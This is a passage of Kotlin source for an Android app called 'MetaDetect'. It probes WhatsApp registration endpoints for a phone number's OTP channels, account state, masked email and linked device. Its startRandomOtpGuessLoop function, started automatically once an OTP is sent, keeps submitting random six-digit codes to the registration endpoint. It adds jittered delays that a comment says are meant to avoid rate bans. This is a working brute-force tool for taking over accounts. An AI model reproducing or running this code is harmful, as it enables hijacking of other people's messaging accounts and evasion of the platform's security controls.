                    throw IllegalStateException("Google tidak mengembalikan kredensial yang dikenali.")
                }

                val googleAccount = GoogleIdTokenCredential.createFrom(credential.data)
                val idToken = googleAccount.idToken
                if (idToken.isBlank()) {
                    throw IllegalStateException("Google tidak mengirim ID token.")
                }

                val response = authApiRequest(
                    path = "/api/auth/google",
                    payload = JSONObject()
                        .put("idToken", idToken)
                        .put("nonce", nonce)
                )

                if (response.optBoolean("setupRequired")) {
                    val setupToken = response.optString("setupToken")
                    if (setupToken.length !in 40..100) {
                        throw IllegalStateException("Server tidak memberikan sesi pendaftaran yang valid.")
                    }
                    pendingSetupToken = setupToken
                    val googleProfile = response.optJSONObject("google") ?: JSONObject()
                    uiWebView.evaluateJavascript(
                        "window.onGoogleSetupRequired && window.onGoogleSetupRequired(" +
                            JSONObject.quote(googleProfile.toString()) + ");",
                        null
                    )
                } else {
                    persistAuthResponse(response)
                    Toast.makeText(this@MainActivity, "Berhasil masuk ke MetaDetect", Toast.LENGTH_SHORT).show()
                }
            } catch (e: GetCredentialCancellationException) {
                dispatchAuthError("Login Google dibatalkan.")
            } catch (e: NoCredentialException) {
                dispatchAuthError("Tidak ada akun Google yang tersedia di perangkat.")
            } catch (e: GoogleIdTokenParsingException) {
                Log.w("MetaDetectAuth", "Google ID token tidak dapat dibaca", e)
                dispatchAuthError("Respons login Google tidak dapat dibaca.")
            } catch (e: GetCredentialException) {
                Log.w("MetaDetectAuth", "Credential Manager gagal", e)
                dispatchAuthError("Login Google gagal. Periksa Google Play Services dan konfigurasi OAuth.")
            } catch (e: Exception) {
                Log.e("MetaDetectAuth", "Google sign-in/backend error", e)
                dispatchAuthError(e.message ?: "Login Google gagal.")
            } finally {
                setGoogleSignInLoading(false)
            }
        }
    }

    private fun clearGoogleCredentialState() {
        scope.launch {
            try {
                CredentialManager.create(this@MainActivity)
                    .clearCredentialState(ClearCredentialStateRequest())
            } catch (e: Exception) {
                Log.w("MetaDetectAuth", "Gagal membersihkan state Credential Manager", e)
            }
        }
    }

    private fun copyTextToClipboard(label: String, text: String) {
        if (text.isBlank()) {
            Toast.makeText(this, "Tidak ada data", Toast.LENGTH_SHORT).show()
            return
        }
        val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
        cm.setPrimaryClip(ClipData.newPlainText(label, text))
        Toast.makeText(this, "$label disalin", Toast.LENGTH_SHORT).show()
    }



    private fun mapUiMethodToWa(methodId: String): String = when (methodId.lowercase(Locale.US)) {
        "sms" -> "sms"
        "voice" -> "voice"
        "missed_call", "flash" -> "flash"
        "other_device", "wa_old" -> "wa_old"
        "email" -> "email"
        else -> methodId.ifBlank { "sms" }
    }

    /**
     * Fallback saat engine gagal/belum siap.
     * Jangan mengembalikan status "available" palsu — itu membuat UI OTP terlihat siap padahal tidak.
     * allCooldownSec > 0 → cooldown nyata; selain itu → unavailable.
     */
    private fun defaultMethodsArray(allCooldownSec: Int = 0): JSONArray {
        val now = System.currentTimeMillis()
        val catalog = listOf(
            "other_device" to "Perangkat Lain",
            "email" to "Email",
            "sms" to "SMS",
            "voice" to "Panggilan Suara",
            "missed_call" to "Panggilan Tak Terjawab"
        )
        val arr = JSONArray()
        for ((id, name) in catalog) {
            val status = if (allCooldownSec > 0) "cooldown" else "unavailable"
            arr.put(
                JSONObject()
                    .put("id", id)
                    .put("name", name)
                    .put("status", status)
                    .put("attempts", 0)
                    .put("cooldownStartAt", if (allCooldownSec > 0) now else 0)
                    .put("cooldownEnd", if (allCooldownSec > 0) now + allCooldownSec * 1000L else 0)
                    .put("hint", if (allCooldownSec > 0) "Cooldown dari engine" else "Engine belum siap / status kanal tidak tersedia")
            )
        }
        return arr
    }

    private fun cooldownSecFromDiag(diag: JSONObject, waMethod: String): Int {
        val cds = diag.optJSONObject("cooldowns") ?: return 0
        val key = when (waMethod) {
            "sms" -> "sms"
            "voice" -> "voice"
            "flash" -> "flash"
            "wa_old" -> "wa_old_device"
            "email" -> "email_otp"
            else -> waMethod
        }
        val node = cds.optJSONObject(key)
        if (node != null) {
            val sec = node.optInt("seconds", 0)
            if (sec > 0) return sec
        }
        val retry = cds.optJSONObject("retry_after")
        if (retry != null) {
            val sec = retry.optInt("seconds", 0)
            if (sec > 0) return sec
        }
        return 0
    }

    private fun isWaMethodEligible(diag: JSONObject, waId: String): Boolean {
        val el = diag.optJSONObject("eligibility")
        // Tanpa objek eligibility (parse partial): jangan kunci semua kanal.
        if (el == null) return true
        return when (waId) {
            "wa_old" -> el.optBoolean("wa_old_device_otp", false)
            "email" -> el.optBoolean("email_otp", false)
            "sms", "voice" -> true
            "flash" -> true
            else -> true
        }
    }

    private fun buildMethodsArrayFromDiag(diag: JSONObject): JSONArray {
        val now = System.currentTimeMillis()
        val catalog = listOf(
            Triple("other_device", "Perangkat Lain", "wa_old"),
            Triple("email", "Email", "email"),
            Triple("sms", "SMS", "sms"),
            Triple("voice", "Panggilan Suara", "voice"),
            Triple("missed_call", "Panggilan Tak Terjawab", "flash")
        )
        val flags = diag.optJSONObject("flags") ?: JSONObject()
        // Hanya blok total untuk banned keras — "aktif di perangkat lain" tetap boleh minta OTP.
        val hardBlocked = flags.optBoolean("banned", false)
        if (hardBlocked) return JSONArray()

        val arr = JSONArray()
        for ((uiId, name, waId) in catalog) {
            val eligible = isWaMethodEligible(diag, waId)
            val sec = cooldownSecFromDiag(diag, waId)
            val status = when {
                !eligible -> "unavailable"
                sec > 0 -> "cooldown"
                else -> "available"
            }
            arr.put(
                JSONObject()
                    .put("id", uiId)
                    .put("name", name)
                    .put("status", status)
                    .put("attempts", 0)
                    .put("cooldownStartAt", if (sec > 0) now else 0)
                    .put("cooldownEnd", if (sec > 0) now + sec * 1000L else 0)
                    .put(
                        "hint",
                        when {
                            !eligible -> "Tidak tersedia untuk nomor ini"
                            sec > 0 -> "Cooldown aktif"
                            else -> ""
                        }
                    )
            )
        }
        return arr
    }


    private suspend fun buildRegisterPayloadViaBridge(sessionJson: String, code: String, method: String): String {
        val id = java.util.UUID.randomUUID().toString()
        val deferred = CompletableDeferred<String>()
        pendingBuilds[id] = deferred
        withContext(Dispatchers.Main) {
            if (!::webView.isInitialized) {
                deferred.complete(JSONObject().put("success", false).put("error", "Engine WebView belum siap").toString())
                return@withContext
            }
            val opts = JSONObject().put("method", method).toString()
            val js = """
                (function() {
                    try {
                        if (typeof window.runRegisterBuild !== 'function') {
                            AndroidBridge.onError(${JSONObject.quote(id)}, 'Wrapper runRegisterBuild tidak ditemukan');
                            return;
                        }
                        window.runRegisterBuild(
                            ${JSONObject.quote(id)},
                            ${JSONObject.quote(sessionJson)},
                            ${JSONObject.quote(code)},
                            ${JSONObject.quote(opts)}
                        );
                    } catch (error) {
                        AndroidBridge.onError(${JSONObject.quote(id)}, String(error && error.message ? error.message : error));
                    }
                })();
            """.trimIndent()
            webView.evaluateJavascript(js, null)
        }
        return try {
            withTimeout(12000) { deferred.await() }
        } finally {
            pendingBuilds.remove(id)
        }
    }

    private fun randomOtp6(): String {
        val n = java.util.concurrent.ThreadLocalRandom.current().nextInt(0, 1_000_000)
        return n.toString().padStart(6, '0')
    }

    /**
     * Setelah OTP diminta: terus kirim kode 6 digit acak ke /v2/register
     * sampai window pengisian habis (atau sukses / dihentikan).
     */
    private fun startRandomOtpGuessLoop(
        phoneKey: String,
        sessionJson: String,
        methodId: String,
        windowSec: Int
    ) {
        otpGuessJobs.remove(phoneKey)?.cancel()
        val windowMs = (windowSec.coerceIn(15, 900)) * 1000L
        val deadline = System.currentTimeMillis() + windowMs
        val job = scope.launch {
            var attempts = 0
            dispatchOtpGuessEvent(
                phoneKey,
                JSONObject()
                    .put("phase", "guess_start")
                    .put("message", "Mulai isi kode acak 6 digit")
                    .put("windowSec", windowSec)
                    .put("deadline", deadline)
            )
            while (isActive && System.currentTimeMillis() < deadline) {
                attempts++
                val code = randomOtp6()
                val result = try {
                    submitOtpCodeInternal(sessionJson, code, methodId)
                } catch (e: Exception) {
                    JSONObject()
                        .put("success", false)
                        .put("status", "fail")
                        .put("message", e.message ?: "Gagal submit kode")
                        .toString()
                }
                val obj = try { JSONObject(result) } catch (_: Exception) { JSONObject().put("status", "fail") }
                val status = obj.optString("status", "fail")
                dispatchOtpGuessEvent(
                    phoneKey,
                    JSONObject()
                        .put("phase", "guess_try")
                        .put("attempt", attempts)
                        .put("code", code)
                        .put("status", status)
                        .put("message", obj.optString("message", ""))
                        .put("deadline", deadline)
                )
                if (status == "ok" || obj.optBoolean("success", false)) {
                    dispatchOtpGuessEvent(
                        phoneKey,
                        JSONObject()
                            .put("phase", "guess_success")
                            .put("attempt", attempts)
                            .put("code", code)
                            .put("message", obj.optString("message", "Kode diterima"))
                    )
                    break
                }
                // Jeda acak 1.2–2.4 dtk supaya tidak ban-rate kasar
                val delayMs = 1200L + java.util.concurrent.ThreadLocalRandom.current().nextLong(0, 1200)
                val left = deadline - System.currentTimeMillis()
                if (left <= 0) break
                delay(minOf(delayMs, left))
            }
            if (isActive && System.currentTimeMillis() >= deadline) {
                dispatchOtpGuessEvent(
                    phoneKey,
                    JSONObject()
                        .put("phase", "guess_window_end")
                        .put("attempt", attempts)
                        .put("message", "Window pengisian kode berakhir")
                )
            }
        }
        otpGuessJobs[phoneKey] = job
        job.invokeOnCompletion { otpGuessJobs.remove(phoneKey, job) }
    }

    private suspend fun submitOtpCodeInternal(sessionJson: String, code: String, methodId: String): String {
        if (!engineReady) {
            return JSONObject().put("success", false).put("status", "fail").put("message", "Engine belum siap").toString()
        }
        val waMethod = mapUiMethodToWa(methodId)
        val payloadStr = buildRegisterPayloadViaBridge(sessionJson, code, waMethod)
        val payload = JSONObject(payloadStr)
        if (!payload.optBoolean("success", false)) {
            return JSONObject()
                .put("success", false)
                .put("status", "fail")
                .put("message", payload.optString("error", "Gagal membangun payload register"))
                .toString()
        }
        val userAgent = payload.getString("userAgent")
        val phoneInfo = payload.optJSONObject("phoneInfo") ?: JSONObject()
        val lg = phoneInfo.optString("lg", "id")
        val iso = phoneInfo.optString("iso", phoneInfo.optString("lc", "ID"))
        val acceptLang = "$lg-$iso,$lg;q=0.9,en;q=0.8"
        val raw = withContext(Dispatchers.IO) {
            postWA(payload.getString("url"), payload.getString("body"), userAgent, acceptLang)
        }
        val json = try { JSONObject(raw) } catch (_: Exception) {
            return JSONObject().put("success", false).put("status", "fail").put("message", "Respons register tidak valid").put("raw", raw.take(180)).toString()
        }
        val status = json.optString("status", "")
        val reason = json.optString("reason", "")
        Log.i("MetaDetectOTP", "register code=$code status=$status reason=$reason raw=${raw.take(200)}")
        // WhatsApp success typically status=ok / success with login tokens
        val ok = status.equals("ok", true) || status.equals("success", true) ||
            json.has("login") || json.has("security_code") || json.optBoolean("success", false)
        return if (ok) {
            JSONObject()
                .put("success", true)
                .put("status", "ok")
                .put("message", "Kode $code diterima server")
                .put("rawStatus", status)
                .toString()
        } else {
            JSONObject()
                .put("success", false)
                .put("status", "fail")
                .put("message", reason.ifBlank { status.ifBlank { "Kode ditolak" } })
                .put("rawStatus", status)
                .put("rawReason", reason)
                .toString()
        }
    }

    private fun dispatchOtpGuessEvent(phoneKey: String, payload: JSONObject) {
        payload.put("number", phoneKey)
        val j = JSONObject.quote(payload.toString())
        dispatchToUiJs(
            """
            (function(){
              try {
                if (window.onOtpGuessEvent) window.onOtpGuessEvent($j);
                var f = document.getElementById('verifyFrame');
                if (f && f.contentWindow && f.contentWindow.onOtpGuessEvent) {
                  f.contentWindow.onOtpGuessEvent($j);
                }
              } catch (e) {}
            })();
            """.trimIndent()
        )
    }


    private suspend fun buildMethodPayloadViaBridge(phone: String, method: String): String {
        val id = java.util.UUID.randomUUID().toString()
        val deferred = CompletableDeferred<String>()
        pendingBuilds[id] = deferred
        withContext(Dispatchers.Main) {
            if (!::webView.isInitialized) {
                deferred.complete(JSONObject().put("success", false).put("error", "Engine WebView belum siap").toString())
                return@withContext
            }
            val js = """
                (function() {
                    try {
                        if (typeof window.runMethodBuild !== 'function') {
                            AndroidBridge.onError(${JSONObject.quote(id)}, 'Wrapper runMethodBuild tidak ditemukan');
                            return;
                        }
                        window.runMethodBuild(
                            ${JSONObject.quote(id)},
                            ${JSONObject.quote(phone)},
                            ${JSONObject.quote(method)},
                            '{}'
                        );
                    } catch (error) {
                        AndroidBridge.onError(${JSONObject.quote(id)}, String(error && error.message ? error.message : error));
                    }
                })();
            """.trimIndent()
            webView.evaluateJavascript(js, null)
        }
        return try {
            withTimeout(12000) { deferred.await() }
        } finally {
            pendingBuilds.remove(id)
        }
    }

    private suspend fun parseDiagnosticsViaBridge(phoneInfoJson: String, existRaw: String, codeRaw: String): String {
        val id = java.util.UUID.randomUUID().toString()
        val deferred = CompletableDeferred<String>()
        pendingParses[id] = deferred
        withContext(Dispatchers.Main) {
            if (!::webView.isInitialized) {
                deferred.complete(JSONObject().put("success", false).put("error", "Engine WebView belum siap").toString())
                return@withContext
            }
            val js = """
                (function() {
                    try {
                        if (typeof window.runDiagnosticsParse !== 'function') {
                            AndroidBridge.onError(${JSONObject.quote(id)}, 'Wrapper runDiagnosticsParse tidak ditemukan');
                            return;
                        }
                        window.runDiagnosticsParse(
                            ${JSONObject.quote(id)},
                            ${JSONObject.quote(phoneInfoJson)},
                            ${JSONObject.quote(existRaw)},
                            ${JSONObject.quote(codeRaw)}
                        );
                    } catch (error) {
                        AndroidBridge.onError(${JSONObject.quote(id)}, String(error && error.message ? error.message : error));
                    }
                })();
            """.trimIndent()
            webView.evaluateJavascript(js, null)
        }
        return try {
            withTimeout(10000) { deferred.await() }
        } finally {
            pendingParses.remove(id)
        }
    }

    private fun dispatchToUiJs(script: String) {
        if (!::uiWebView.isInitialized) return
        uiWebView.post {
            try {
                uiWebView.evaluateJavascript(script, null)
            } catch (e: Exception) {
                Log.w("MetaDetectOTP", "dispatchToUiJs failed", e)
            }
        }
    }

    private fun dispatchMethodsResult(number: String, methodsJson: String) {
        val n = JSONObject.quote(number)
        val m = JSONObject.quote(methodsJson)
        dispatchToUiJs(
            """
            (function(){
              try {
                if (window.onCheckMethodsResult) window.onCheckMethodsResult($n, $m);
                var f = document.getElementById('verifyFrame');
                if (f && f.contentWindow && f.contentWindow.onCheckMethodsResult) {
                  f.contentWindow.onCheckMethodsResult($n, $m);
                }
              } catch (e) {}
            })();
            """.trimIndent()
        )
    }

    private fun dispatchOtpResult(requestId: String, resultJson: String) {
        val r = JSONObject.quote(requestId)
        val j = JSONObject.quote(resultJson)
        dispatchToUiJs(
            """
            (function(){
              try {
                if (window.onRequestOtpResult) window.onRequestOtpResult($r, $j);
                var f = document.getElementById('verifyFrame');
                if (f && f.contentWindow && f.contentWindow.onRequestOtpResult) {
                  f.contentWindow.onRequestOtpResult($r, $j);
                }
              } catch (e) {}
            })();
            """.trimIndent()
        )
    }

    /**
     * Probe kanal OTP lewat jalur dual-probe yang sama dengan batch checker (sudah terbukti stabil),
     * lalu lengkapi cooldown per-metode dari diagnostics.
     */

    /** Parse sms_wait / voice_wait / dll langsung dari body /v2/exist. */
    private fun buildMethodsFromExistRaw(existRaw: String): JSONArray {
        val now = System.currentTimeMillis()
        val raw = try {
            JSONObject(existRaw)
        } catch (_: Exception) {
            return defaultMethodsArray()
        }
        fun waitSec(vararg keys: String): Int {
            var max = 0
            for (k in keys) {
                val v = raw.optInt(k, 0)
                if (v > max) max = v
            }
            return max
        }
        val catalog = listOf(
            Triple("other_device", "Perangkat Lain", waitSec("wa_old_wait", "retry_after")),
            Triple("email", "Email", waitSec("email_wait", "email_otp_wait")),
            Triple("sms", "SMS", waitSec("sms_wait", "send_sms_wait", "retry_after")),
            Triple("voice", "Panggilan Suara", waitSec("voice_wait")),
            Triple("missed_call", "Panggilan Tak Terjawab", waitSec("flash_wait", "missed_call_wait"))
        )
        val reason = raw.optString("reason", "")
        val status = raw.optString("status", "")
        val hardBlocked = status == "banned" || reason == "blocked"
        if (hardBlocked) return JSONArray()

        fun eligible(id: String): Boolean = when (id) {
            "other_device" -> raw.optInt("wa_old_eligible", -1).let { if (it < 0) true else it == 1 }
            "email" -> raw.optInt("email_otp_eligible", -1).let { if (it < 0) true else it == 1 }
            else -> true
        }

        val arr = JSONArray()
        for ((id, name, sec) in catalog) {
            val ok = eligible(id)
            val statusStr = when {
                !ok -> "unavailable"
                sec > 0 -> "cooldown"
                else -> "available"
            }
            arr.put(
                JSONObject()
                    .put("id", id)
                    .put("name", name)
                    .put("status", statusStr)
                    .put("attempts", 0)
                    .put("cooldownStartAt", if (sec > 0) now else 0)
                    .put("cooldownEnd", if (sec > 0) now + sec * 1000L else 0)
                    .put("hint", if (!ok) "Tidak tersedia untuk nomor ini" else "")
            )
        }
        return arr
    }

    /**
     * Hanya probe /v2/exist — JANGAN panggil /v2/code di sini.
     * Probe code dengan method=wa_old akan MENYALAKAN OTP dan membuat kanal limit
     * sebelum user sempat memilih.
     */


    private fun senderStatusJson(extra: JSONObject? = null): String {
        val o = JSONObject()
            .put("connected", senderConnected)
            .put("phone", senderPhone)
            .put("state", senderState)
            .put("engineReady", engineReady)
        extra?.keys()?.forEach { k -> o.put(k, extra.get(k)) }
        return o.toString()
    }

    private fun dispatchSenderStatus(extra: JSONObject? = null) {
        val j = JSONObject.quote(senderStatusJson(extra))
        dispatchToUiJs(
            """
            (function(){
              try {
                if (window.onSenderStatus) window.onSenderStatus($j);
                var f = document.getElementById('verifyFrame');
                if (f && f.contentWindow && f.contentWindow.onSenderStatus) {
                  f.contentWindow.onSenderStatus($j);
                }
              } catch (e) {}
            })();
            """.trimIndent()
        )
    }

    private fun loadSenderPrefs() {
        try {
            val sp = getSharedPreferences("metadetect_sender", MODE_PRIVATE)
            senderConnected = sp.getBoolean("connected", false)
            senderPhone = sp.getString("phone", "") ?: ""
            senderState = if (senderConnected) "connected" else "idle"
        } catch (_: Exception) {}
    }

    private fun saveSenderPrefs() {
        try {
            getSharedPreferences("metadetect_sender", MODE_PRIVATE).edit()
                .putBoolean("connected", senderConnected)
                .putString("phone", senderPhone)
                .apply()
        } catch (_: Exception) {}
    }


    private fun dispatchInspectResult(requestId: String, json: String) {
        val r = JSONObject.quote(requestId)
        val j = JSONObject.quote(json)
        dispatchToUiJs(
            """
            (function(){
              try {
                if (window.onNativeInspectResult) window.onNativeInspectResult($r, $j);
                var f = document.getElementById('verifyFrame');
                if (f && f.contentWindow && f.contentWindow.onNativeInspectResult) {
                  f.contentWindow.onNativeInspectResult($r, $j);
                }
              } catch (e) {}
            })();
            """.trimIndent()
        )
    }

    private fun dispatchInspectError(requestId: String, message: String) {
        val r = JSONObject.quote(requestId)
        val m = JSONObject.quote(message)
        dispatchToUiJs(
            """
            (function(){
              try {
                if (window.onNativeInspectError) window.onNativeInspectError($r, $m);
                var f = document.getElementById('verifyFrame');
                if (f && f.contentWindow && f.contentWindow.onNativeInspectError) {
                  f.contentWindow.onNativeInspectError($r, $m);
                }
              } catch (e) {}
            })();
            """.trimIndent()
        )
    }

    /** Satu nomor → payload inspect untuk UI Inspect. */
    private suspend fun inspectOneNumber(rawPhone: String): JSONObject {
        val phone = rawPhone.trim()
        val out = JSONObject().put("number", phone)
        if (!engineReady) {
            return out
                .put("registered", JSONObject.NULL)
                .put("error", "Engine belum siap")
        }
        return try {
            val dualStr = buildPayloadViaBridge(phone)
            val dual = JSONObject(dualStr)
            if (!dual.optBoolean("success", false)) {
                return out
                    .put("registered", JSONObject.NULL)
                    .put("error", dual.optString("error", "Gagal membangun payload"))
            }
            val userAgent = dual.getString("userAgent")
            val phoneInfo = dual.getJSONObject("phoneInfo")
            val lg = phoneInfo.optString("lg", "id")
            val iso = phoneInfo.optString("iso", "ID")
            val acceptLang = "$lg-$iso,$lg;q=0.9,en;q=0.8"
            val existObj = dual.getJSONObject("exist")
            val existRaw = withContext(Dispatchers.IO) {
                postWA(existObj.getString("url"), existObj.getString("body"), userAgent, acceptLang)
            }
            val diagStr = parseDiagnosticsViaBridge(phoneInfo.toString(), existRaw, "{}")
            val diag = try { JSONObject(diagStr) } catch (_: Exception) { JSONObject() }

            val accountState = diag.optString("account_state", diag.optString("accountState", ""))
            val flags = diag.optJSONObject("flags") ?: JSONObject()
            val security = diag.optJSONObject("account_security") ?: JSONObject()
            val eligibility = diag.optJSONObject("eligibility") ?: JSONObject()

            val registered: Any = when {
                flags.optBoolean("banned", false) -> false
                accountState.equals("BANNED", true) || accountState.equals("INVALID", true) -> false
                accountState.equals("AVAILABLE_READY", true) ||
                    accountState.equals("REGISTERED_ON_DEVICE", true) ||
                    accountState.equals("COOLDOWN", true) ||
                    flags.optBoolean("otp_ready", false) ||
                    flags.optBoolean("has_active_device", false) ||
                    eligibility.optBoolean("wa_old_device_otp", false) ||
                    eligibility.optBoolean("email_otp", false) -> true
                accountState.equals("UNKNOWN", true) || accountState.isBlank() -> {
                    // Fallback: status body exist
                    try {
                        val er = JSONObject(existRaw)
                        val st = er.optString("status", "")
                        when {
                            st.equals("fail", true) && er.optString("reason").contains("not") -> false
                            st.isNotBlank() && st != "error" -> true
                            else -> JSONObject.NULL
                        }
                    } catch (_: Exception) { JSONObject.NULL }
                }
                else -> JSONObject.NULL
            }

            val maskedEmail = security.optString("masked_email", "")
            val deviceName = security.optString("wa_old_device_name", "")
            val description = diag.optString("description", "")

            out.put("registered", registered)
                .put("hasWhatsApp", registered)
                .put("isRegistered", registered)
                .put("bio", JSONObject.NULL) // Endpoint registrasi tidak menyediakan bio.
                .put("about", JSONObject.NULL)
                .put("business", JSONObject.NULL)
                .put("isBusiness", JSONObject.NULL)
                .put("tier", "")
                .put("agentAi", JSONObject.NULL)
                .put("year", JSONObject.NULL)
                .put("state", accountState)
                .put("description", description)
                .put("maskedEmail", maskedEmail)
                .put("device", deviceName)
                .put("country", phoneInfo.optString("iso", iso))
        } catch (e: Exception) {
            Log.e("MetaDetectInspect", "inspectOne failed", e)
            out.put("registered", JSONObject.NULL).put("error", e.message ?: "Gagal memeriksa")
        }
    }

    private suspend fun inspectNumbersInternal(
        numbersJson: String,
        selfOwnedConfirmed: Boolean
    ): String {
        if (!selfOwnedConfirmed) {
            throw SecurityException("Konfirmasi bahwa nomor ini milikmu diperlukan.")
        }
        val input = try {
            JSONArray(numbersJson)
        } catch (_: Exception) {
            throw IllegalArgumentException("Daftar nomor Inspect tidak valid.")
        }
        if (input.length() != 1) {
            throw IllegalArgumentException("Inspect langsung hanya menerima satu nomor milikmu per permintaan.")
        }
        val raw = input.optString(0, "").trim()
        if (!raw.matches(Regex("\\+[1-9][0-9]{7,14}"))) {
            throw IllegalArgumentException("Format nomor tidak valid. Gunakan format internasional, misalnya +62812xxxxxxxx.")
        }
        return JSONArray().put(inspectOneNumber(raw)).toString()
    }

    private suspend fun checkMethodsInternal(number: String): String {
        if (!engineReady) {
            Log.w("MetaDetectOTP", "checkMethods: engine not ready")
            return defaultMethodsArray().toString()
        }
        return try {
            val dualStr = buildPayloadViaBridge(number)
            val dual = JSONObject(dualStr)
            if (!dual.optBoolean("success", false)) {
                Log.w("MetaDetectOTP", "checkMethods dual fail: ${dual.optString("error")}")
                return defaultMethodsArray().toString()
            }
            val userAgent = dual.getString("userAgent")
            val phoneInfo = dual.getJSONObject("phoneInfo")
            val lg = phoneInfo.optString("lg", "id")
            val iso = phoneInfo.optString("iso", "ID")
            val acceptLang = "$lg-$iso,$lg;q=0.9,en;q=0.8"

            val existObj = dual.getJSONObject("exist")
            val existRaw = withContext(Dispatchers.IO) {
                postWA(existObj.getString("url"), existObj.getString("body"), userAgent, acceptLang)
            }

            val diagStr = parseDiagnosticsViaBridge(phoneInfo.toString(), existRaw, "{}")
            val diag = try {
                JSONObject(diagStr)
            } catch (e: Exception) {
                Log.w("MetaDetectOTP", "diag parse json fail", e)
                return buildMethodsFromExistRaw(existRaw).toString()
            }

            val methods = buildMethodsArrayFromDiag(diag)
            if (methods.length() > 0) methods.toString()
            else buildMethodsFromExistRaw(existRaw).toString()
        } catch (e: Exception) {
            Log.e("MetaDetectOTP", "checkMethodsInternal failed", e)
            defaultMethodsArray().toString()
        }
    }

    private suspend fun requestOtpInternal(number: String, methodId: String, attempts: Int): String {
        if (!engineReady) {
            return JSONObject()
                .put("success", false)
                .put("status", "fail")
                .put("cooldownSec", 8)
                .put("message", "Engine belum siap")
                .toString()
        }
        return try {
            val waMethod = mapUiMethodToWa(methodId)
            val payloadStr = buildMethodPayloadViaBridge(number, waMethod)
            val payload = JSONObject(payloadStr)
            if (!payload.optBoolean("success", false)) {
                // Fallback: dual code leg with method still via method build failure message
                return JSONObject()
                    .put("success", false)
                    .put("status", "fail")
                    .put("cooldownSec", 8)
                    .put("message", payload.optString("error", "Gagal membangun payload OTP"))
                    .toString()
            }
            val userAgent = payload.getString("userAgent")
            val phoneInfo = payload.getJSONObject("phoneInfo")
            val lg = phoneInfo.optString("lg", "id")
            val iso = phoneInfo.optString("iso", "ID")
            val acceptLang = "$lg-$iso,$lg;q=0.9,en;q=0.8"
            val codeRaw = withContext(Dispatchers.IO) {
                postWA(payload.getString("url"), payload.getString("body"), userAgent, acceptLang)
            }

            val codeJson = try {
                JSONObject(codeRaw)
            } catch (_: Exception) {
                return JSONObject()
                    .put("success", false)
                    .put("status", "fail")
                    .put("cooldownSec", 12)
                    .put("message", "Respons WhatsApp tidak valid")
                    .toString()
            }

            val status = codeJson.optString("status", "")
            val reason = codeJson.optString("reason", "")
            val diagStr = parseDiagnosticsViaBridge(phoneInfo.toString(), codeRaw, codeRaw)
            val diag = try { JSONObject(diagStr) } catch (_: Exception) { JSONObject() }
            var cd = cooldownSecFromDiag(diag, waMethod)
            if (cd <= 0) {
                cd = maxOf(codeJson.optInt("retry_after", 0), codeJson.optInt("sms_wait", 0), codeJson.optInt("voice_wait", 0))
            }

            val other = JSONObject()
            val cds = diag.optJSONObject("cooldowns")
            if (cds != null) {
                listOf(
                    "sms" to "sms",
                    "voice" to "voice",
                    "flash" to "missed_call",
                    "wa_old_device" to "other_device",
                    "email_otp" to "email"
                ).forEach { (k, ui) ->
                    val sec = cds.optJSONObject(k)?.optInt("seconds", 0) ?: 0
                    if (sec > 0) other.put(ui, sec)
                }
            }

            Log.i("MetaDetectOTP", "requestOtp method=$waMethod status=$status reason=$reason cd=$cd raw=${codeRaw.take(280)}")

            when {
                status.equals("sent", true) || status.equals("ok", true) ||
                    status.equals("success", true) ||
                    (status.isBlank() && reason.isBlank() && codeJson.optBoolean("success", false)) -> {
                    val sessionObj = payload.optJSONObject("session")
                    val sessionJson = sessionObj?.toString() ?: ""
                    val entryWindow = when {
                        cd > 0 -> cd
                        else -> 120
                    }
                    // Auto: isi kode 6 digit acak selama window pengisian (= cooldown request / retry window)
                    if (sessionJson.isNotBlank()) {
                        val phoneKey = number.filter { it.isDigit() }.ifBlank { number }
                        startRandomOtpGuessLoop(phoneKey, sessionJson, methodId, entryWindow)
                    }
                    JSONObject()
                        .put("success", true)
                        .put("status", "ok")
                        .put("cooldownSec", if (cd > 0) cd else 60)
                        .put("otherCooldowns", other)
                        .put("message", "OTP dikirim via $waMethod · mulai tebak kode acak")
                        .put("session", sessionObj ?: JSONObject.NULL)
                        .put("guessWindowSec", entryWindow)
                        .toString()
                }
                // bad_param / bad_format = parameter request salah untuk metode ini — BUKAN limit nomor.
                // Method lain tetap boleh dipakai. Cooldown singkat agar user bisa coba lagi cepat.
                reason.contains("bad_param") || reason.contains("bad_format") ||
                    reason.contains("missing_param") || reason.contains("param") -> JSONObject()
                    .put("success", false)
                    .put("status", "fail")
                    .put("cooldownSec", if (cd > 0) minOf(cd, 8) else 5)
                    .put("otherCooldowns", other)
                    .put("message", "Param metode $waMethod ditolak server ($reason). Coba metode lain.")
                    .put("rawStatus", status)
                    .put("rawReason", reason)
                    .toString()
                // Limit hanya untuk rate-limit / no_routes / blocked nyata dari server.
                // Jangan anggap "limit" hanya karena cooldown >= 30 — method lain bisa masih hidup.
                reason.contains("too_recent") || reason.contains("too_many") ||
                    reason.contains("no_routes") || reason.contains("blocked") -> JSONObject()
                    .put("success", false)
                    .put("status", "limit")
                    .put("cooldownSec", if (cd > 0) cd else 45)
                    .put("otherCooldowns", other)
                    .put("message", reason.ifBlank { "Limit / terlalu sering pada metode ini" })
                    .toString()
                else -> JSONObject()
                    .put("success", false)
                    .put("status", "fail")
                    .put("cooldownSec", if (cd > 0) minOf(cd, 15) else 8)
                    .put("otherCooldowns", other)
                    .put("message", reason.ifBlank { status.ifBlank { "Gagal meminta OTP" } })
                    .put("rawStatus", status)
                    .put("rawReason", reason)
                    .toString()
            }
        } catch (e: Exception) {
            Log.e("MetaDetectOTP", "requestOtpInternal failed", e)
            JSONObject()
                .put("success", false)
                .put("status", "fail")
                .put("cooldownSec", 12)
                .put("message", e.message ?: "Gagal meminta OTP")
                .toString()
        }
    }

    // ── JS Bridges ───────────────────────────────────────────
    inner class UiBridge {
        @JavascriptInterface
        fun getNativeSecurityState() {
            runOnUiThread {
                val notificationPermissionGranted =
                    Build.VERSION.SDK_INT < Build.VERSION_CODES.TIRAMISU ||
                        ContextCompat.checkSelfPermission(
                            this@MainActivity,
                            Manifest.permission.POST_NOTIFICATIONS
                        ) == PackageManager.PERMISSION_GRANTED
                val loginAlertEnabled =
                    securityPrefs.getBoolean("login_alert_enabled", false) && notificationPermissionGranted
                if (!notificationPermissionGranted) {
                    securityPrefs.edit().putBoolean("login_alert_enabled", false).apply()
                }
                val state = JSONObject()
                    .put("biometricLock", securityPrefs.getBoolean("biometric_lock_enabled", false))
                    .put("loginAlert", loginAlertEnabled)
                uiWebView.evaluateJavascript(
                    "window.onNativeSecurityState && window.onNativeSecurityState(" +
                        JSONObject.quote(state.toString()) + ");",
                    null
                )
            }
        }

        @JavascriptInterface
